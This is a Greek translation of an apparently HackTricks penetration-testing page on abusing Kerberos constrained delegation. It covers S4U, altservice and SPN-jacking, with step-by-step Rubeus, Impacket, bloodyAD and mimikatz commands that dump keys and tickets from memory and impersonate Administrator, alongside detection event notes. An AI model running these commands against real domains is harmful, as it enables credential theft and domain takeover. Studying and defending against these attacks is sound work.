# <span class="translation-source-anchor" id="constrained-delegation"></span>Περιορισμένη ανάθεση

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="constrained-delegation-1"></span>Περιορισμένη ανάθεση

Χρησιμοποιώντας αυτό, ένας διαχειριστής τομέα μπορεί να **επιτρέψει** σε έναν υπολογιστή να **προσποιηθεί ότι είναι χρήστης ή υπολογιστής** σε οποιαδήποτε **υπηρεσία** ενός μηχανήματος.

- **Υπηρεσία για χρήστη προς τον εαυτό της (_S4U2self_):** Κάθε **λογαριασμός υπηρεσίας που κατέχει ένα SPN** μπορεί συνήθως να αποκτήσει ένα TGS προς τον εαυτό του για λογαριασμό οποιουδήποτε χρήστη. Αν ο λογαριασμός έχει επίσης το [TrustedToAuthForDelegation](<https://msdn.microsoft.com/en-us/library/aa772300(v=vs.85).aspx>) (T2A4D) στο _userAccountControl_, αυτό το TGS είναι **προωθήσιμο**, γεγονός που καθιστά τη μετάβαση πρωτοκόλλου άμεσα χρήσιμη για την **κλασική περιορισμένη ανάθεση**.
- **Υπηρεσία για χρήστη μέσω διακομιστή μεσολάβησης (_S4U2proxy_):** Ένας **λογαριασμός υπηρεσίας** μπορεί να αποκτήσει ένα TGS για λογαριασμό ενός χρήστη προς τα SPN που αναφέρονται στο **msDS-AllowedToDelegateTo**. Το εισιτήριο τεκμηρίωσης που χρησιμοποιείται στο S4U2Proxy πρέπει να είναι ένα **προωθήσιμο** εισιτήριο προς την υπηρεσία ανάθεσης: είτε ένα πραγματικό εισιτήριο πελάτη προς υπηρεσία που καταγράφηκε από το θύμα είτε ένα εισιτήριο που δημιουργήθηκε με **S4U2Self + T2A4D**.

**Σημείωση**: Αν ένας χρήστης έχει επισημανθεί ως «_Ο λογαριασμός είναι ευαίσθητος και δεν μπορεί να ανατεθεί_» στο AD ή είναι μέλος της ομάδας **Protected Users**, συνήθως **δεν θα μπορείτε να προσποιηθείτε ότι είστε αυτός** μέσω περιορισμένης ανάθεσης. Σε σύγχρονους τομείς, προτιμήστε υλικό **AES** αντί για παραδοχές που βασίζονται αποκλειστικά στο RC4 όταν στοχεύετε λογαριασμούς με ενεργοποιημένη την ανάθεση.

Αυτό σημαίνει ότι, αν **παραβιάσετε το hash της υπηρεσίας** , μπορείτε να **προσποιηθείτε ότι είστε χρήστες** και να αποκτήσετε **πρόσβαση** για λογαριασμό τους σε οποιαδήποτε **υπηρεσία** στα υποδεικνυόμενα μηχανήματα (πιθανή **κλιμάκωση δικαιωμάτων**).

Επιπλέον, **δεν θα έχετε πρόσβαση μόνο στην υπηρεσία στην οποία μπορεί να προσποιηθεί ότι είναι ο χρήστης, αλλά και σε οποιαδήποτε υπηρεσία** , επειδή δεν ελέγχεται το SPN (το όνομα της υπηρεσίας που ζητήθηκε· στο εισιτήριο αυτό το τμήμα δεν είναι κρυπτογραφημένο/υπογεγραμμένο). Επομένως, αν έχετε πρόσβαση στην **υπηρεσία CIFS** , μπορείτε επίσης να αποκτήσετε πρόσβαση στην **υπηρεσία HOST** , χρησιμοποιώντας, για παράδειγμα, τη σημαία `/altservice` στο Rubeus. Η ίδια αδυναμία εναλλαγής SPN γίνεται αντικείμενο εκμετάλλευσης από το **Impacket getST -altservice** και άλλα εργαλεία.

Επίσης, η **πρόσβαση στην υπηρεσία LDAP σε DC** είναι απαραίτητη για την εκμετάλλευση ενός **DCSync**.

```bash:Enumerate
# Powerview
Get-DomainUser -TrustedToAuth | select userprincipalname, name, msds-allowedtodelegateto
Get-DomainComputer -TrustedToAuth | select userprincipalname, name, msds-allowedtodelegateto

#ADSearch
ADSearch.exe --search "(&(objectCategory=computer)(msds-allowedtodelegateto=*))" --attributes cn,dnshostname,samaccountname,msds-allowedtodelegateto --json
```

```bash:Linux / LDAP enumeration
# NetExec: enumerate constrained / unconstrained / RBCD in one shot
nxc ldap dc.corp.local -u user -p 'Password123!' --find-delegation

# bloodyAD / msldap: LDAP-first enumeration from Linux
bloodyAD -H dc.corp.local -d corp.local -u user -p 'Password123!' msldap constrained
bloodyAD -H dc.corp.local -d corp.local -u user -p 'Password123!' msldap s4u2proxy
```

**Σημείωση για τον χειριστή:** μην βασίζεστε μόνο σε στιγμιότυπα οθόνης του **ADUC** ή του BloodHound για τον έλεγχο των **gMSA/sMSA** . Αυτοί οι λογαριασμοί συχνά δεν εμφανίζουν τη συνήθη καρτέλα Delegation, γι’ αυτό απαριθμήστε απευθείας τα ακατέργαστα γνωρίσματα **`userAccountControl`** και **`msDS-AllowedToDelegateTo`** .

```bash:Quick Way
# Generate TGT + TGS impersonating a user knowing the hash
Rubeus.exe s4u /user:sqlservice /domain:testlab.local /rc4:2b576acbe6bcfda7294d6bd18041b8fe /impersonateuser:administrator /msdsspn:"CIFS/dcorp-mssql.dollarcorp.moneycorp.local" /altservice:ldap /ptt
```

### <span class="translation-source-anchor" id="protocol-transition-vs-kerberos-only-constrained-delegation"></span>Μετάβαση πρωτοκόλλου έναντι περιορισμένης ανάθεσης μόνο με Kerberos

Αν ο παραβιασμένος λογαριασμός έχει **T2A4D**, συνήθως μπορείτε να ολοκληρώσετε ολόκληρη την αλυσίδα **`S4U2Self -> S4U2Proxy`** έχοντας μόνο το κλειδί/TGT της υπηρεσίας.<sup>[[2]](#references)</sup>

Αν έχει μόνο το **`msDS-AllowedToDelegateTo`** (την κλασική λειτουργία **«Χρήση μόνο Kerberos»** ), η ανάθεση μπορεί και πάλι να είναι εκμεταλλεύσιμη, αλλά το εισιτήριο τεκμηρίωσης για το S4U2Proxy πρέπει να είναι ένα **προωθήσιμο εισιτήριο χρήστη προς υπηρεσία** για την υπηρεσία ανάθεσης. Μία επιλογή είναι η καταγραφή ενός TGS του θύματος από το **LSASS/ccache** και η εισαγωγή του στο δεύτερο στάδιο (`/tgs:` στο Rubeus). Ένα εισιτήριο S4U2Self που **δεν είναι προωθήσιμο** **δεν** αρκεί για κλασική περιορισμένη ανάθεση· αν αυτό είναι το μοναδικό εισιτήριο τεκμηρίωσης που έχετε, εξετάστε αντί γι’ αυτό την [Περιορισμένη ανάθεση βάσει πόρων](resource-based-constrained-delegation.md).<sup>[[2]](#references)</sup>

Μια άλλη υπό όρους επιλογή είναι ένα πρώτο βήμα [RBCD](resource-based-constrained-delegation.md) προς την υπηρεσία ανάθεσης: αν αυτό παράγει ένα **προωθήσιμο** εισιτήριο για τον επιδιωκόμενο χρήστη και την υπηρεσία, το εισιτήριο μπορεί να δοκιμαστεί ως τεκμήριο για ένα επόμενο βήμα S4U2Proxy μόνο με Kerberos. Επιβεβαιώστε τις σημαίες του πρώτου εισιτηρίου, το SPN της υπηρεσίας ανάθεσης, τη λίστα επιτρεπόμενων στόχων της και τυχόν περιορισμούς ανάθεσης του χρήστη· ο έλεγχος ενός γνωρίσματος RBCD από μόνος του δεν τεκμηριώνει το δεύτερο βήμα.

### <span class="translation-source-anchor" id="cross-domain-constrained-delegation-notes-2025"></span>Σημειώσεις για περιορισμένη ανάθεση μεταξύ τομέων (2025+)

Από τον **Windows Server 2012/2012 R2** , το KDC υποστηρίζει **περιορισμένη ανάθεση μεταξύ τομέων/δασών** μέσω των επεκτάσεων S4U2Proxy. Οι σύγχρονες εκδόσεις (Windows Server 2016–2025) διατηρούν αυτήν τη συμπεριφορά και προσθέτουν δύο SID PAC για να υποδεικνύουν τη μετάβαση πρωτοκόλλου:<sup>[[1]](#references)</sup>

- `S-1-18-1` (**AUTHENTICATION_AUTHORITY_ASSERTED_IDENTITY**) όταν ο χρήστης έχει πιστοποιηθεί κανονικά.
- `S-1-18-2` (**SERVICE_ASSERTED_IDENTITY**) όταν μια υπηρεσία δήλωσε την ταυτότητα μέσω μετάβασης πρωτοκόλλου.

Αναμένετε `SERVICE_ASSERTED_IDENTITY` στο PAC όταν χρησιμοποιείται μετάβαση πρωτοκόλλου μεταξύ τομέων, γεγονός που επιβεβαιώνει ότι το βήμα S4U2Proxy ολοκληρώθηκε με επιτυχία.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="impacket--linux-tooling-altservice--full-s4u"></span>Εργαλεία Impacket / Linux (altservice και πλήρες S4U)

Οι πρόσφατες εκδόσεις του Impacket (0.11.x+) παρέχουν την ίδια αλυσίδα S4U και εναλλαγή SPN με το Rubeus:<sup>[[2]](#references)</sup>

```bash
# Get TGT for delegating service (hash/aes)
getTGT.py contoso.local/websvc$ -hashes :8c6264140d5ae7d03f7f2a53088a291d

# S4U2self + S4U2proxy in one go, impersonating Administrator to CIFS then swapping to HOST
getST.py -spn CIFS/dc.contoso.local -altservice HOST/dc.contoso.local \
         -impersonate Administrator contoso.local/websvc$ \
         -hashes :8c6264140d5ae7d03f7f2a53088a291d -k -dc-ip 10.10.10.5

# Inject resulting ccache
export KRB5CCNAME=Administrator.ccache
smbclient -k //dc.contoso.local/C$ -c 'dir'

# If you already have a ticket/ccache for the right host, rewrite only the service class offline
# (same SPN-swapping idea as Rubeus /altservice)
tgssub.py -in Administrator.ccache -out Administrator_HOST.ccache -altservice host/dc.contoso.local
export KRB5CCNAME=Administrator_HOST.ccache
```

Αν προτιμάτε να δημιουργήσετε πρώτα το ST του χρήστη (π.χ. διαθέτετε μόνο κατακερματισμό εκτός σύνδεσης), συνδυάστε το **ticketer.py** με το **getST.py** για το S4U2Proxy. Το `tgssub.py` είναι επίσης χρήσιμο όταν έχετε ήδη ένα λειτουργικό ccache και χρειάζεται μόνο να αλλάξετε την κλάση υπηρεσίας για τον ίδιο κεντρικό υπολογιστή. Δείτε το ανοιχτό ζήτημα #1713 του Impacket για τα τρέχοντα προβλήματα (KRB_AP_ERR_MODIFIED όταν το πλαστό ST δεν αντιστοιχεί στο κλειδί SPN).<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="spn-jacking-redirecting-a-constrained-delegation-target"></span>SPN-jacking: ανακατεύθυνση ενός στόχου περιορισμένης ανάθεσης

Η κλασική περιορισμένη ανάθεση εξουσιοδοτεί μια **συμβολοσειρά SPN** στο `msDS-AllowedToDelegateTo`, όχι ένα αμετάβλητο SID στόχου. Κατά τη διάρκεια του S4U2Proxy, το KDC επιλύει τον λογαριασμό που έχει αυτήν τη στιγμή το συγκεκριμένο SPN και κρυπτογραφεί το δελτίο υπηρεσίας με το μακροπρόθεσμο κλειδί αυτού του λογαριασμού. Επομένως, ο έλεγχος του λογαριασμού ανάθεσης, μαζί με δικαίωμα `WriteSPN` σε έναν άλλο λογαριασμό υπηρεσίας/υπολογιστή, μπορεί να ανακατευθύνει έναν αμετάβλητο περιορισμό ανάθεσης χωρίς `SeEnableDelegationPrivilege`.<sup>[[5]](#references)[[6]](#references)</sup>

Υπάρχουν δύο παραλλαγές:<sup>[[5]](#references)</sup>

- **Ghost SPN-jacking:** το επιτρεπόμενο SPN έχει ορφανέψει επειδή ο προηγούμενος κάτοχός του διαγράφηκε, μετονομάστηκε ή αφαιρέθηκε το SPN του. Προσθέστε το απευθείας στον επιθυμητό λογαριασμό-στόχο.
- **Live SPN-jacking:** το SPN εξακολουθεί να ανήκει σε έναν λογαριασμό-πηγή. Η επικύρωση για διπλότυπα SPN συνήθως εμποδίζει την εγγραφή στον προορισμό, επομένως απαιτείται `WriteSPN` και στα δύο αντικείμενα: αφαιρέστε το από την πηγή, προσθέστε το στον στόχο, λάβετε το δελτίο και επαναφέρετε την αρχική καταχώριση.

Η ακόλουθη αφαιρετική ροή εργασιών Linux μεταφέρει ένα επιτρεπόμενο SPN, εκτελεί S4U ως ο παραβιασμένος κύριος ανάθεσης και ξαναγράφει το όνομα υπηρεσίας του δελτίου σε μια χρήσιμη υπηρεσία στον νέο στόχο.<sup>[[5]](#references)[[6]](#references)</sup>

```bash
# Omit this deletion for a ghost SPN
bloodyAD --host "$DC" -d "$DOMAIN" -u "$WRITER" -p "$PASSWORD" \
  msldap delspn "$SOURCE_DN" "$DELEGATED_SPN"

bloodyAD --host "$DC" -d "$DOMAIN" -u "$WRITER" -p "$PASSWORD" \
  msldap addspn "$TARGET_DN" "$DELEGATED_SPN"

getST.py -dc-ip "$DC_IP" -spn "$DELEGATED_SPN" \
  -impersonate Administrator -altservice "cifs/$TARGET_FQDN" \
  "$DOMAIN/$DELEGATING_ACCOUNT:$DELEGATING_PASSWORD"
```

Το `-altservice` είναι η δεύτερη, ξεχωριστή λειτουργία. Το δελτίο S4U2Proxy κρυπτογραφήθηκε για τον λογαριασμό που έχει πλέον το `$DELEGATED_SPN`· επειδή το όνομα υπηρεσίας του δελτίου (`sname`) βρίσκεται έξω από το κρυπτογραφημένο σώμα του δελτίου, τα εργαλεία μπορούν να αντικαταστήσουν την κλάση υπηρεσίας/το όνομα κεντρικού υπολογιστή με κάποιο άλλο, του οποίου η υπηρεσία χρησιμοποιεί το ίδιο κλειδί λογαριασμού. Το SPN-jacking αλλάζει πρώτα **ποιο κλειδί λογαριασμού** προστατεύει το δελτίο, ενώ η αντικατάσταση κλάσης υπηρεσίας αλλάζει **πού παρουσιάζεται το δελτίο**.<sup>[[5]](#references)[[6]](#references)</sup>

Για live jacking, αντιστρέψτε αμέσως τις δύο εγγραφές LDAP μετά τη λήψη του δελτίου, ώστε να μην προκληθεί διακοπή στη νόμιμη υπηρεσία. Σε DC όπου είναι ενεργοποιημένος ο έλεγχος λογαριασμών υπολογιστή, αναζητήστε το συμβάν ασφαλείας **4742** , στο οποίο το `servicePrincipalName` αφαιρείται από έναν υπολογιστή και προστίθεται λίγο αργότερα σε έναν άλλο, ειδικά όταν το όνομα κεντρικού υπολογιστή του SPN διαφέρει από το `dNSHostName` του προορισμού. Συσχετίστε το με το συμβάν **4769**: το S4U2Self παρουσιάζει τον ίδιο λογαριασμό ως πελάτη/υπηρεσία, ενώ το S4U2Proxy συμπληρώνει τις **Μεταβαθείσες υπηρεσίες**.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="configuring-delegation-on-a-controlled-account"></span>Ρύθμιση ανάθεσης σε ελεγχόμενο λογαριασμό

Αυτή η μέθοδος απαιτεί **αποτελεσματική πρόσβαση εγγραφής** στα χαρακτηριστικά ανάθεσης του λογαριασμού υπολογιστή ή υπηρεσίας (για παράδειγμα, `GenericAll` ή `WriteDACL` και στη συνέχεια αλλαγή ACL) **και** το δικαίωμα χρήστη `SeEnableDelegationPrivilege` για τον λογαριασμό που πραγματοποιεί την αλλαγή LDAP. Η Microsoft απαιτεί αυτό το δικαίωμα όταν τροποποιείται το `msDS-AllowedToDelegateTo`· τα δικαιώματα ελέγχου του αντικειμένου από μόνα τους δεν αρκούν για να το παρακάμψουν. Ελέγξτε και τις δύο προϋποθέσεις πριν χρησιμοποιήσετε ένα πρόγραμμα-πελάτη LDAP, όπως το **bloodyAD** , για να ορίσετε ανάθεση μετάβασης πρωτοκόλλου.<sup>[[Microsoft ADTS modify-operation security checks](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/c714e48c-ea21-48b0-913d-fc065ab3dda3)]</sup>

```bash
# Set TRUSTED_TO_AUTH_FOR_DELEGATION and point delegation to CIFS/DC
KRB5CCNAME=owned.ccache bloodyAD -d corp.local -k --host dc.corp.local add uac WEBSRV$ -f TRUSTED_TO_AUTH_FOR_DELEGATION
KRB5CCNAME=owned.ccache bloodyAD -d corp.local -k --host dc.corp.local set object WEBSRV$ msDS-AllowedToDelegateTo -v 'cifs/dc.corp.local'
```

Ένας υπάρχων λογαριασμός υπολογιστή μπορεί να είναι υποψήφιος ακόμη κι όταν το `ms-DS-MachineAccountQuota` είναι μηδέν· αυτό το όριο αφορά την προεπιλεγμένη διαδικασία δημιουργίας νέου υπολογιστή και όχι τα δικαιώματα σε ένα υπάρχον αντικείμενο. Για να χρησιμοποιήσετε τη ρυθμισμένη ανάθεση, χρειάζεστε επίσης πρόσβαση στο κλειδί ή τον κωδικό πρόσβασης του λογαριασμού ανάθεσης, έγκυρο όνομα κύριας υπηρεσίας και έναν χρήστη-στόχο του οποίου τα διαπιστευτήρια επιτρέπεται να εκχωρηθούν. Αυτές οι προϋποθέσεις και τα πραγματικά δικαιώματα πρόσβασης στον κατάλογο πρέπει να ελέγχονται ξεχωριστά.

- Βήμα 1: **Λήψη TGT της επιτρεπόμενης υπηρεσίας**

```bash:Get TGT
# The first step is to get a TGT of the service that can impersonate others
## If you are SYSTEM in the server, you might take it from memory
.\Rubeus.exe triage
.\Rubeus.exe dump /luid:0x3e4 /service:krbtgt /nowrap

# If you are SYSTEM, you might get the AES key or the RC4 hash from memory and request one
## Get AES/RC4 with mimikatz
mimikatz sekurlsa::ekeys

## Request with aes
tgt::ask /user:dcorp-adminsrv$ /domain:sub.domain.local /aes256:babf31e0d787aac5c9cc0ef38c51bab5a2d2ece608181fb5f1d492ea55f61f05
.\Rubeus.exe asktgt /user:dcorp-adminsrv$ /aes256:babf31e0d787aac5c9cc0ef38c51bab5a2d2ece608181fb5f1d492ea55f61f05 /opsec /nowrap

# Request with RC4
tgt::ask /user:dcorp-adminsrv$ /domain:sub.domain.local /rc4:8c6264140d5ae7d03f7f2a53088a291d
.\Rubeus.exe asktgt /user:dcorp-adminsrv$ /rc4:cc098f204c5887eaa8253e7c2749156f /outfile:TGT_websvc.kirbi
```

> [!WARNING]
> Υπάρχουν **και άλλοι τρόποι για να αποκτήσετε ένα εισιτήριο TGT** ή το **RC4** ή το **AES256** , χωρίς να είστε SYSTEM στον υπολογιστή, όπως το Printer Bug και η απεριόριστη ανάθεση, η αναμετάδοση NTLM και η κατάχρηση της υπηρεσίας πιστοποιητικών Active Directory
>
> **Αρκεί να έχετε αυτό το εισιτήριο TGT (ή το hash του) για να πραγματοποιήσετε αυτήν την επίθεση χωρίς να παραβιάσετε ολόκληρο τον υπολογιστή.**

- Βήμα 2: **Λήψη TGS για την υπηρεσία με πλαστοπροσωπία του χρήστη**

```bash:Using Rubeus
# Obtain a TGS of the Administrator user to self
.\Rubeus.exe s4u /ticket:TGT_websvc.kirbi /impersonateuser:Administrator /outfile:TGS_administrator

# Obtain service TGS impersonating Administrator (CIFS)
.\Rubeus.exe s4u /ticket:TGT_websvc.kirbi /tgs:TGS_administrator_Administrator@DOLLARCORP.MONEYCORP.LOCAL_to_websvc@DOLLARCORP.MONEYCORP.LOCAL /msdsspn:"CIFS/dcorp-mssql.dollarcorp.moneycorp.local" /outfile:TGS_administrator_CIFS

#Impersonate Administrator on different service (HOST)
.\Rubeus.exe s4u /ticket:TGT_websvc.kirbi /tgs:TGS_administrator_Administrator@DOLLARCORP.MONEYCORP.LOCAL_to_websvc@DOLLARCORP.MONEYCORP.LOCAL /msdsspn:"CIFS/dcorp-mssql.dollarcorp.moneycorp.local" /altservice:HOST /outfile:TGS_administrator_HOST

# Get S4U TGS + Service impersonated ticket in 1 cmd (instead of 2)
.\Rubeus.exe s4u /impersonateuser:Administrator /msdsspn:"CIFS/dcorp-mssql.dollarcorp.moneycorp.local" /user:dcorp-adminsrv$ /ticket:TGT_websvc.kirbi /nowrap

#Load ticket in memory
.\Rubeus.exe ptt /ticket:TGS_administrator_CIFS_HOST-dcorp-mssql.dollarcorp.moneycorp.local
```

```bash:kekeo + Mimikatz
#Obtain a TGT for the constrained-delegation user
tgt::ask /user:dcorp-adminsrv$ /domain:dollarcorp.moneycorp.local /rc4:8c6264140d5ae7d03f7f2a53088a291d

#Get a TGS for the service you are allowed (in this case time) and for other one (in this case LDAP)
tgs::s4u /tgt:TGT_dcorpadminsrv$@DOLLARCORP.MONEYCORP.LOCAL_krbtgt~dollarcorp.moneycorp.local@DOLLAR CORP.MONEYCORP.LOCAL.kirbi /user:Administrator@dollarcorp.moneycorp.local /service:time/dcorp-dc.dollarcorp.moneycorp.LOCAL|ldap/dcorpdc.dollarcorp.moneycorp.LOCAL

#Load the TGS in memory
Invoke-Mimikatz -Command '"kerberos::ptt TGS_Administrator@dollarcorp.moneycorp.local@DOLLARCORP.MONEYCORP.LOCAL_ldap~ dcorp-dc.dollarcorp.moneycorp.LOCAL@DOLLARCORP.MONEYCORP.LOCAL_ALT.kirbi"'
```

[**Περισσότερες πληροφορίες στο ired.team.**](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-kerberos-constrained-delegation) και [**https://posts.specterops.io/kerberosity-killed-the-domain-an-offensive-kerberos-overview-eb04b1402c61**](https://posts.specterops.io/kerberosity-killed-the-domain-an-offensive-kerberos-overview-eb04b1402c61)<sup>[[3]](#references)[[4]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [Επισκόπηση της περιορισμένης ανάθεσης Kerberos (Microsoft Learn, 2025)](https://learn.microsoft.com/en-us/windows-server/security/kerberos/kerberos-constrained-delegation-overview)
- [2] [Κατάχρηση ανάθεσης με το Impacket (Μέρος 2): Περιορισμένη ανάθεση (Black Hills, 2025)](https://www.blackhillsinfosec.com/abusing-delegation-with-impacket-part-2/)
- [3] [Περιορισμένη ανάθεση Kerberos (ired.team)](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-kerberos-constrained-delegation)
- [4] [Η Kerberosity κατέστρεψε τον τομέα: Μια επιθετική επισκόπηση του Kerberos (SpecterOps)](https://posts.specterops.io/kerberosity-killed-the-domain-an-offensive-kerberos-overview-eb04b1402c61)
- [5] [Elad Shamir - SPN-jacking: Μια ειδική περίπτωση κατάχρησης του WriteSPN](https://www.semperis.com/blog/spn-jacking-an-edge-case-in-writespn-abuse/)
- [6] [0xdf - HTB Πειρατής](https://0xdf.gitlab.io/2026/09/05/htb-pirate.html)

{{#include ../../banners/hacktricks-training.md}}
